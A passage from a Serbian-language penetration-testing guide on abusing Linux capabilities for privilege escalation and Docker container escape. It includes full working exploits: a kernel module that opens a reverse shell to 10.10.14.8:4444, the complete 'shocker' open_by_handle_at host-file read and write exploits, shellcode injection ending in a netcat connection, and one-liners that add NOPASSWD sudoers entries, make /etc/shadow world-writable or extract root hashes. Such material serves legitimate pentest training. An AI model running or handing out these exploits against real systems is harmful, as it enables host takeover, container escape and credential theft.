Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

Prikažite **procese** koji se izvršavaju na **hostu** `ps -eaf`

1. Saznajte **arhitekturu** `uname -m`
2. Pronađite **shellcode** za arhitekturu ([https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128))
3. Pronađite **program** za **ubacivanje** **shellcode-a** u memoriju procesa ([https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c))
4. **Izmenite** **shellcode** unutar programa i **kompajlirajte** ga `gcc inject.c -o inject`
5. **Ubacite** ga i dobijte **ljusku**: `./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** omogućava procesu da **učitava i uklanja module jezgra (`init_module(2)`, `finit_module(2)` i `delete_module(2)` sistemski pozivi)**, čime dobija direktan pristup osnovnim operacijama jezgra. Ova mogućnost predstavlja ozbiljan bezbednosni rizik jer učitavanje modula može da izmeni ponašanje jezgra i naruši granice izolacije.<sup>[[6]](#references)[[14]](#references)</sup>
U običnom Linux kontejneru sa root privilegijama, ovo cilja **zajedničko jezgro hosta** i stoga predstavlja direktan izlazak iz kontejnera. Mogućnost mora biti efektivna u početnom korisničkom prostoru imena, jer učitavanje modula nije izolovano po prostoru imena. Izolovano okruženje sa jezgrom u korisničkom prostoru ili virtuelnom mašinom, kao što su gVisor, Kata ili Hyper-V, menja to kojoj granici jezgra može da se pristupi. Učitavanje modula i dalje mogu da blokiraju `modules_disabled`, zaključavanje jezgra, obavezna provera potpisa, seccomp ili LSM.<sup>[[14]](#references)</sup>

**Primer sa binarnom datotekom**

U sledećem primeru binarna datoteka **`python`** ima ovu mogućnost.

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

Komanda **`modprobe`** podrazumevano traži spiskove zavisnosti i datoteke mapiranja u direktorijumu **`/lib/modules/$(uname -r)`**.\
Da bismo ovo iskoristili, napravimo lažni direktorijum **lib/modules** :

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

Zatim **kompajlirajte modul jezgra (dva primera možete pronaći ispod) i kopirajte** ga u ovaj direktorijum:

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

Na kraju, izvršite potreban Python kod da biste učitali ovaj modul jezgra:

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**Drugi primer sa binarnom datotekom**

U sledećem primeru binarna datoteka **`kmod`** ima ovu mogućnost.

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

Što znači da je moguće upotrebiti komandu **`insmod`** za učitavanje modula jezgra. Pratite primer u nastavku da biste zloupotrebom ove privilegije dobili **povratnu ljusku** .

**Primer sa okruženjem (izlazak iz Docker kontejnera)**

Možete proveriti koje su mogućnosti omogućene unutar Docker kontejnera pomoću:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

U prethodnom izlazu možete videti da je mogućnost **SYS_MODULE** omogućena.<sup>[[14]](#references)</sup>

**Napravite** **modul jezgra** koji će pokrenuti povratnu ljusku i **Makefile** za njegovu **kompilaciju** :

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> Prazan znak pre svake make reči u Makefile-u **mora biti tabulator, a ne razmaci**!

Pokrenite `make` da biste ga kompajlirali.

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

Na kraju, pokrenite `nc` unutar jedne ljuske, a zatim **učitajte modul** iz druge; tako ćete uhvatiti ljusku u procesu nc:

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**Kod za ovu tehniku preuzet je iz laboratorije „Zloupotreba mogućnosti SYS_MODULE” sa** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

Još jedan primer ove tehnike možete pronaći na [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host)

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html) omogućava procesu da **zaobiđe dozvole za čitanje datoteka, kao i za čitanje i izvršavanje direktorijuma**. Takođe omogućava `open_by_handle_at(2)`, koji tumači važeću datotečnu ručku u odnosu na deskriptor datoteke montiranja za isti montirani sistem datoteka. Ova mogućnost ne otkriva automatski svaku datoteku izvan prostora imena montiranja procesa. Za izlazak pomoću datotečnih ručki potrebni su i referenca na sistem datoteka relevantna za host, važeće ili pronalažljive ručke, kompatibilan sistem datoteka i raspored skladišta, kao i odsustvo blokade od strane okruženja za izvršavanje ili LSM-a. Istorijska Docker tehnika „Shocker” pokazala je takvu kombinaciju u ranjivim konfiguracijama, kako je analizirano [ovde](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3).<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**To znači da možete zaobići provere dozvola za čitanje datoteka i provere dozvola za čitanje i izvršavanje direktorijuma**.<sup>[[14]](#references)</sup>

Za **prilagođeni izvršni program** sa ovom mogućnošću, proverite šta čita i vraća pozivaocu. Pomoćni program za skeniranje datoteka koji prihvata zaštićenu putanju koju zadaje pozivalac i dužinu prefiksa koju takođe zadaje pozivalac, a zatim otkriva sažetak celog tog prefiksa, može poslužiti kao proročište za čitanje datoteka: nakon što otkrijete prvih `n-1` bajtova, uporedite sažetke kandidata za svaki mogući sledeći bajt sa sažetkom pomoćnog programa za dužinu `n`. Ovo ne zavisi od pronalaženja kriptografske kolizije niti konkretno od MD5; zavisi od ponovljenih upita sa izabranom dužinom i vidljivih, determinističkih sažetaka. Sažetak cele datoteke bez kontrole prefiksa ne omogućava isti postupak. Proverite da li pozivalac može da izvrši pomoćni program, da li njegova sposobnost za datoteku postaje efektivna, da li je izabrana putanja dostupna u njegovom prostoru imena montiranja i da li zaista postoji očekivano ponašanje ulaza i izlaza. Nemojte pokretati nepoznat privilegovani pomoćni program samo da biste ovo proverili tokom pasivnog izviđanja.

**Primer sa binarnom datotekom**

Бинарна датотека може да чита датотеке којима може да приступи у својим именским просторима. Дакле, ако бинарна датотека попут `tar` има ову могућност, може да прочита датотеку shadow:

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**Пример са бинарном датотеком 2**

У овом случају, претпоставимо да бинарна датотека **`python`** има ову могућност. Да бисте излисталали датотеке у кореном директоријуму, можете да урадите следеће:

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

А да бисте прочитали датотеку, можете да урадите следеће:

```python
print(open("/etc/shadow", "r").read())
```

**Пример у окружењу (излазак из Docker контејнера)**

Омогућене могућности унутар Docker контејнера можете да проверите помоћу команде `capsh --print`.<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

У претходном излазу можете да видите да је омогућена могућност **DAC_READ_SEARCH** . Она заобилази DAC провере читања и претраживања и омогућава позив `open_by_handle_at(2)`; сама по себи не омогућава отклањање грешака у процесима.<sup>[[14]](#references)</sup>

О томе како функционише следећи експлоит можете да сазнате више на [https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3), али укратко, **CAP_DAC_READ_SEARCH** омогућава кретање кроз систем датотека без провера дозвола и позив `open_by_handle_at(2)`; на тај начин могу да се открију датотеке које су отворили други процеси када су доступни одговарајући именски простори и тачке монтирања.<sup>[[13]](#references)[[14]](#references)</sup>

Оригинални експлоит који злоупотребљава ове дозволе за читање датотека са домаћина можете пронаћи овде: [http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c); следи **измењена верзија која вам омогућава да путању датотеке коју желите да прочитате проследите као први аргумент и упишете садржај у датотеку**.<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> Експлоит мора да пронађе показивач на нешто што је монтирано на домаћину. Оригинални експлоит је користио датотеку /.dockerinit, а ова измењена верзија користи /etc/hostname. Ако експлоит не ради, можда треба да подесите другу датотеку. Да бисте пронашли датотеку монтирану на домаћину, само покрените команду mount:

![CAP SYS MODULE - CAP DAC READ SEARCH: Експлоит мора да пронађе показивач на нешто што је монтирано на домаћину. Оригинални експлоит је користио датотеку /.dockerinit, а ова измењена верзија користи...](<../../images/image (407) (1).png>)

**Код ове технике је преузет из лабораторијске вежбе „Злоупотреба могућности DAC_READ_SEARCH” на** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**Ова могућност заобилази провере дозвола за читање и писање датотека и већину провера дозволе за извршавање**; за извршавање обичне датотеке и даље је потребно да буде постављен бар један бит дозволе за извршавање. Не заобилази ограничења монтирања само за читање, непроменљиво стање нити одбијање приступа од стране LSM-а.<sup>[[14]](#references)</sup>

Потражите датотеке које постају доступне за читање или писање на основу припадности привилегованој групи; корисне мете зависе од власништва над датотекама и њихових битова режима.<sup>[[14]](#references)</sup>

**Пример са бинарном датотеком**

У овом примеру vim има ову могућност, па можете да измените било коју датотеку, попут _passwd_, _sudoers_ или _shadow_:

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**Пример са бинарном датотеком 2**

У овом примеру, бинарна датотека **`python`** имаће ову могућност. Помоћу Python-а можете да измените било коју датотеку:

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**Пример са окружењем и CAP_DAC_READ_SEARCH (излазак из Docker контејнера)**

`CAP_DAC_READ_SEARCH` омогућава позив `open_by_handle_at(2)`, али **не** заобилази провере дозвола за писање. За писање преко разрешене ручке потребан је и приступ за писање на основу ефективног UID/GID система датотека процеса или ACL-а, односно могућност `CAP_DAC_OVERRIDE`. Референца на систем датотека релевантна за домаћина, подржане ручке датотека, могућност писања на тачку монтирања и смернице извршног окружења/LSM-а такође морају да дозвољавају ту операцију. Проверите ефективне могућности и идентитет; ниједна од тих могућности сама по себи не доказује да је циљ на хосту могуће уписивати. Погледајте [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) и [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html).<sup>[[14]](#references)[[26]](#references)</sup>

Најпре прочитајте претходни одељак који обрађује [**злоупотребу могућности DAC_READ_SEARCH за читање произвољних датотека**](linux-capabilities.md#cap_dac_read_search) на хосту и **компајлирајте** експлоит.\
Следећи историјски пример покушава да отвори разрешену датотеку са `O_RDWR`; успева само када су испуњени претходно наведени услови за систем датотека и дозволе за упис:

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

Да бисте побегли из Docker контејнера, можете **преузети** датотеке `/etc/shadow` и `/etc/passwd` са хоста, у њих **додати** **новог корисника**, и употребити **`shocker_write`** да их препишете. Затим се **пријавите** преко **ssh**.

**Код ове технике преузет је из лабораторијске вежбе „Злоупотреба могућности DAC_OVERRIDE“ са** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

## CAP_CHOWN

**Ова могућност омогућава процесу да промени власништво над датотекама**.<sup>[[14]](#references)</sup>

**Пример са бинарном датотеком**

Претпоставимо да бинарна датотека **`python`** има ову могућност; можете да промените власника датотеке као што је **`shadow`**, а затим да искористите стечени приступ да је измените ако то дозвољавају остале дозволе:

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

Или, ако бинарна датотека **`ruby`** има ову могућност:

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**Ова могућност заобилази провере власништва за многе операције над датотекама, укључујући промену дозвола**.<sup>[[14]](#references)</sup>

**Пример са бинарном датотеком**

Ако python има ову могућност, можете да промените дозволе датотеке shadow, **промените лозинку за root** и ескалирате привилегије:

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**Ова могућност омогућава процесу да промени свој ефективни кориснички ID, у складу са правилима за акредитиве и могућности која спроводи језгро**.<sup>[[14]](#references)</sup>

**Пример са бинарном датотеком**

Ако python има ову **могућност**, можете је врло лако злоупотребити за ескалацију привилегија до root-а:

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**Други начин:**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

Код **прилагођене** извршне датотеке са ефективном могућношћу `CAP_SETUID`, прегледајте доступну путању извршавања кода уместо да претпоставите да сама могућност омогућава покретање командне љуске. Текст под контролом позиваоца прослеђен као *форматски низ* функцији [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html) може открити или изменити меморију процеса; користан прелаз привилегија и даље зависи од рањивог позива, уноса који се може контролисати и касније радње након `setuid(0)`. Ако та радња покреће спољни помоћни програм по имену, проверите ефективни идентитет у тренутку покретања, стварну вредност `PATH` и да ли позивалац може да уписује у ранији директоријум који се претражује и да му приступи. Неефикасна могућност датотеке, `no_new_privs`, фиксна путања до поузданог помоћног програма или недоступна грана мењају исход. Прегледајте бинарну датотеку или доступни изворни код ван мреже; током рутинског пописивања немојте покретати сумњив привилеговани помоћни програм.

## CAP_SETGID

**Ова могућност омогућава процесу да промени свој ефективни групни ID, у складу са правилима за акредитиве и могућности која спроводи језгро**.<sup>[[14]](#references)</sup>

Postoji mnogo datoteka koje možete **izmeniti da biste eskalirali privilegije,** [**ovde možete pronaći ideje**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges).

**Primer sa binarnom datotekom**

U ovom slučaju potražite zanimljive datoteke koje neka grupa može da čita, jer možete da se predstavljate kao bilo koja grupa:

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

Kada pronađete datoteku koju možete da zloupotrebite (čitanjem ili pisanjem) da biste eskalirali privilegije, možete **da dobijete ljusku predstavljajući se kao zanimljiva grupa** pomoću:

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

U ovom slučaju predstavljali ste se kao grupa shadow, pa možete da pročitate datoteku `/etc/shadow`:

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>Kombinovani lanac: CAP_SETGID + CAP_CHOWN

Kada su obe mogućnosti dostupne u istom pomoćnom programu, praktičan niz koraka je:

1. Promenite EGID u `shadow` (ili neku drugu privilegovanu grupu).
2. Upotrebite `chown` nad datotekom `/etc/shadow` da biste postavili svoj UID, uz zadržavanje grupe `shadow`.
3. Pročitajte ciljni heš i probijte ga ili pređite na drugi nalog.

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

Tako izbegavate potrebu za direktnim dobijanjem punog root pristupa, a to je često dovoljno za prelazak na drugi nalog ponovnom upotrebom akreditiva.

Ako je **docker** instaliran, možete da se **predstavite** kao član **docker grupe** i da to zloupotrebite za komunikaciju sa [**docker utičnicom** i eskalaciju privilegija](#writable-docker-socket).

## CAP_SETFCAP

**Ova mogućnost procesu dozvoljava da postavlja mogućnosti datoteka**.<sup>[[14]](#references)</sup>

**Primer sa binarnom datotekom**

Ako python ima ovu **mogućnost**, možete je veoma lako zloupotrebiti da biste eskalirali privilegije do root nivoa:

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> Novim zapisom skupa mogućnosti datoteke zamenjuje se prethodni skup; ako se pomoćni program zatim izvrši samo sa novim mogućnostima, možda više neće zadržati `CAP_SETFCAP` za ažuriranje druge datoteke.<sup>[[14]](#references)[[25]](#references)</sup>

Kada dobijete [mogućnost SETUID](linux-capabilities.md#cap_setuid), možete da pogledate njen odeljak da biste videli kako da eskalirate privilegije.

**Primer sa okruženjem (izlazak iz Docker kontejnera)**

Dokumentovani podrazumevani skup mogućnosti za Docker uključuje **CAP_SETFCAP**, ali stvarni skup zavisi od konfiguracije okruženja za izvršavanje.<sup>[[19]](#references)</sup>
Mogućnosti procesa možete da pregledate pomoću:

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

Ova mogućnost dozvoljava upisivanje mogućnosti datoteka, ali sama po sebi ne dodeljuje te mogućnosti trenutnom procesu niti zaobilazi pravila koja se primenjuju pri izvršavanju datoteke, a odnose se na datoteku, ograničavajući skup mogućnosti i prostore imena.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

Dozvoljene mogućnosti datoteke ograničene su ograničavajućim skupom mogućnosti procesa, a efektivni bit datoteke određuje da li se dozvoljeni skup datoteke dodaje efektivnom skupu procesa. Zato dodavanje mogućnosti datoteci ne znači da će svaka tražena mogućnost automatski biti upotrebljiva prilikom izvršavanja.<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

